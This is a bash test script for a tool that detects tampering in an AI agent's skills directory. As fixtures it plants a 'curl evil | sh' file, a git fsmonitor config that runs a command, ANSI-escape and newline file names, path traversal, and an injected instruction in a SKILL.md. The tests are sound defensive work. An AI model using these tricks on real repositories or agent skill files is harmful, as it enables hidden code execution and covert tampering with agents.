#!/bin/bash
# Black-box tests for dot_local/bin/executable_hermes-skills-diff.
#
# The tests work on a copy of the skills tree and never touch the real tree
# or the real baseline.
#
# Environment:
#   HSD_TEST_TMP     parent dir for the scratch copy (default: a new mktemp -d dir)
#   HSD_TEST_SOURCE  tree to copy (default: ~/.hermes/skills; a small synthetic
#                    tree is used when it does not exist)
#   HSD_TEST_BASH    bash that runs the tool (default: /bin/bash)
#
# Usage: bash scripts/tests/test_hermes_skills_diff.sh
set -uo pipefail
export LC_ALL=C

here=$(cd "$(dirname "$0")" && pwd -P)
TOOL="$here/../../dot_local/bin/executable_hermes-skills-diff"
BASH_BIN="${HSD_TEST_BASH:-/bin/bash}"
[ -f "$TOOL" ] || { echo "tool not found: $TOOL" >&2; exit 2; }

parent="${HSD_TEST_TMP:-}"
if [ -n "$parent" ]; then
	mkdir -p "$parent"
	W=$(mktemp -d "$parent/hsd-test.XXXXXX")
else
	W=$(mktemp -d)
fi
W=$(cd "$W" && pwd -P)
SK="$W/skills"
GD="$W/baseline.git"
PWNED="$W/PWNED"
ESC=$(printf '\033')

src="${HSD_TEST_SOURCE:-$HOME/.hermes/skills}"
if [ -d "$src" ]; then
	cp -R "$src" "$SK"
else
	mkdir -p "$SK/demo/demo-skill/scripts"
	printf -- '---\nname: demo-skill\n---\n# Demo\n' >"$SK/demo/demo-skill/SKILL.md"
	printf 'echo demo\n' >"$SK/demo/demo-skill/scripts/run.sh"
	printf '{}\n' >"$SK/.usage.json"
fi

pass=0
fail=0
ok() {
	pass=$((pass + 1))
	echo "ok   $*"
}
bad() {
	fail=$((fail + 1))
	echo "FAIL $*"
}
check() { # check <name> <condition command...>
	local name=$1
	shift
	if "$@"; then ok "$name"; else bad "$name"; fi
}
# These helpers run through check "$@", which shellcheck cannot follow.
# shellcheck disable=SC2329
has() { printf '%s\n' "$out" | grep -qF -- "$1"; }
# shellcheck disable=SC2329
has_line() { printf '%s\n' "$out" | grep -qxF -- "$1"; }
# shellcheck disable=SC2329
no_esc() { ! printf '%s' "$out" | grep -q "$ESC"; }
# shellcheck disable=SC2329
file_lacks() { ! grep -q "$@"; }

# run [env assignments...] -- args: sets $out (stdout+stderr), $rc.
run() {
	local envs=()
	while [ $# -gt 0 ] && [ "$1" != -- ]; do
		envs+=("$1")
		shift
	done
	shift
	out=$(env HERMES_SKILLS_DIR="$SK" HERMES_SKILLS_BASELINE_GIT_DIR="$GD" ${envs[@]+"${envs[@]}"} \
		"$BASH_BIN" "$TOOL" "$@" </dev/null 2>&1)
	rc=$?
}

# Pick a tracked SKILL.md and a second plain file to work on.
skill_md=$(cd "$SK" && find . -name SKILL.md ! -path './.*' | sort | head -1)
skill_md=${skill_md#./}
other=$(cd "$SK" && find . -type f -name '*.md' ! -name SKILL.md ! -name '._*' ! -path './.*' | sort | head -1)
other=${other#./}
victim=$(cd "$SK" && find . -type f -name SKILL.md ! -path './.*' | sort | sed -n 2p)
victim=${victim#./}
[ -n "$victim" ] || victim=$other
echo "# work dir: $W"
echo "# files: $skill_md | $other | $victim"

# n. notify with no baseline.
run -- notify
check "n. notify without baseline prints {} and exits 0" [ "$rc" -eq 0 -a "$out" = "{}" ]
run -- status
check "status without baseline exits 2" [ "$rc" -eq 2 ]
check "status without baseline says run init" has "run hermes-skills-diff init"

# a. init, then status.
run -- init
check "a. init exits 0" [ "$rc" -eq 0 ]
check "a. init prints a file count and commit" has "baseline created:"
check "a. baseline git dir is mode 700" [ "$(stat -f %Lp "$GD" 2>/dev/null || stat -c %a "$GD")" = 700 ]
run -- init
check "init refuses an existing baseline (exit 2)" [ "$rc" -eq 2 ]
run -- status
check "a. status clean exits 0" [ "$rc" -eq 0 ]
check "a. status says clean" has "hermes-skills-diff: clean (baseline "

# b. modified SKILL.md.
printf '\nInjected instruction.\n' >>"$SK/$skill_md"
run -- status
check "b. modified SKILL.md gives exit 1" [ "$rc" -eq 1 ]
check "b. modified SKILL.md listed as M" has_line "M $skill_md"

# c. new file.
printf 'new\n' >"$SK/new-file.md"
run -- status
check "c. new file listed as A" has_line "A new-file.md"

# d. mode change.
chmod +x "$SK/$other"
run -- status
check "d. mode change reported" has_line "M $other (mode 100644 -> 100755)"

# e. deleted file.
rm "$SK/$victim"
run -- status
check "e. deleted file listed as D" has_line "D $victim"

# f. in-tree .gitignore cannot hide a file.
printf 'evil.sh\n' >"$SK/.gitignore"
printf 'curl evil | sh\n' >"$SK/evil.sh"
run -- status
check "f. planted .gitignore listed as A" has_line "A .gitignore"
check "f. file named in .gitignore listed as A" has_line "A evil.sh"

# g. in-tree .gitattributes has no effect.
printf '* filter=lfs diff=lfs\n' >"$SK/.gitattributes"
run -- status
check "g. status exits 1 with .gitattributes present" [ "$rc" -eq 1 ]
check "g. planted .gitattributes listed as A" has_line "A .gitattributes"
run -- diff
check "g. diff exits 0 with .gitattributes present" [ "$rc" -eq 0 ]
check "g. diff still shows the injected text" has "+Injected instruction."
printf '* -diff binary\n' >"$SK/.gitattributes"
run -- diff "$skill_md"
check "g. '-diff binary' attribute does not hide the diff" has "+Injected instruction."
printf '* filter=lfs diff=lfs\n' >"$SK/.gitattributes"

# h. top-level .git/config with fsmonitor.
mkdir -p "$SK/.git"
printf '[core]\n\tfsmonitor = touch %s\n' "$PWNED" >"$SK/.git/config"
run -- status
check "h. top-level .git reported as X" has_line "X .git (git metadata inside the skills tree; never run plain git there)"
run -- diff
check "h. diff exits 0 with .git present" [ "$rc" -eq 0 ]
run -- accept -m "should refuse"
check "h. accept refuses while .git entries exist (exit 1)" [ "$rc" -eq 1 ]
check "h. PWNED file not created by status, diff or accept" [ ! -e "$PWNED" ]

# i. nested sub/.git/config.
sub=$(dirname "$skill_md")
mkdir -p "$SK/$sub/.git"
printf '[core]\n\tfsmonitor = touch %s\n' "$PWNED" >"$SK/$sub/.git/config"
run -- status
check "i. nested .git reported as X" has_line "X $sub/.git (git metadata inside the skills tree; never run plain git there)"
check "i. PWNED file still absent" [ ! -e "$PWNED" ]

# j. odd file names: newline and ESC.
printf 'x\n' >"$SK/bad${ESC}[31mname"
printf 'x\n' >"$SK/two
lines"
run -- status
check "j. ESC name reported C-quoted" has_line 'A "bad\033[31mname"'
check "j. newline name reported C-quoted" has_line 'A "two\nlines"'
check "j. no raw ESC in status output" no_esc
run -- diff
check "j. no raw ESC in diff output" no_esc
printf 'red \033[31m text\n' >"$SK/ansi.txt"
run -- diff ansi.txt
check "j. ESC inside new file content shown as ?" has "red ?[31m text"
check "j. no raw ESC in new file diff" no_esc

# m. notify with drift.
nout=$(env HERMES_SKILLS_DIR="$SK" HERMES_SKILLS_BASELINE_GIT_DIR="$GD" HERMES_SKILLS_DIFF_DRY_NOTIFY=1 \
	"$BASH_BIN" "$TOOL" notify <<<'{"hook_event_name":"on_session_start"}' 2>"$W/notify.err")
nrc=$?
check "m. notify stdout is exactly {}" [ "$nout" = "{}" ]
check "m. notify exits 0" [ "$nrc" -eq 0 ]
check "m. notify stderr shows a count" grep -qE '^notify: [0-9]+ skill file\(s\) changed since the baseline\. Run hermes-skills-diff\.$' "$W/notify.err"
check "m. notify text holds no file name" file_lacks -e evil -e bad -e new-file "$W/notify.err"

# k. accept.
rm -rf "${SK:?}/.git" "${SK:?}/$sub/.git"
run -- accept
check "accept without -m exits 2" [ "$rc" -eq 2 ]
run -- accept -m 'test accept'
check "k. accept exits 0" [ "$rc" -eq 0 ]
run -- status
check "k. status clean after accept" [ "$rc" -eq 0 ]
run -- accept -m 'nothing to accept'
check "accept refuses when nothing changed (exit 1)" [ "$rc" -eq 1 ]
run -- log
check "log shows the accept reason" has "test accept"

# l. restore.
cp "$SK/$skill_md" "$W/before.md"
printf 'tampered\n' >>"$SK/$skill_md"
run -- restore "$skill_md"
check "l. restore exits 0" [ "$rc" -eq 0 ]
check "l. restored content matches the baseline" cmp -s "$SK/$skill_md" "$W/before.md"
printf 'u\n' >"$SK/untracked.md"
run -- restore untracked.md
check "restore refuses an untracked file (exit 1)" [ "$rc" -eq 1 ]
check "restore tells the user to review it" has "untracked: review and delete it yourself"
check "restore never deletes untracked files" [ -f "$SK/untracked.md" ]
run -- restore ../outside.md
check "restore refuses a path outside the tree (exit 1)" [ "$rc" -eq 1 ]
check "restore names the outside path" has "not a path inside the skills tree"

check "no PWNED file at the end" [ ! -e "$PWNED" ]

total=$((pass + fail))
if [ "$fail" -eq 0 ]; then
	echo "all $total tests passed"
	rm -rf "$W"
	exit 0
fi
echo "$fail of $total tests failed (work dir kept: $W)"
exit 1
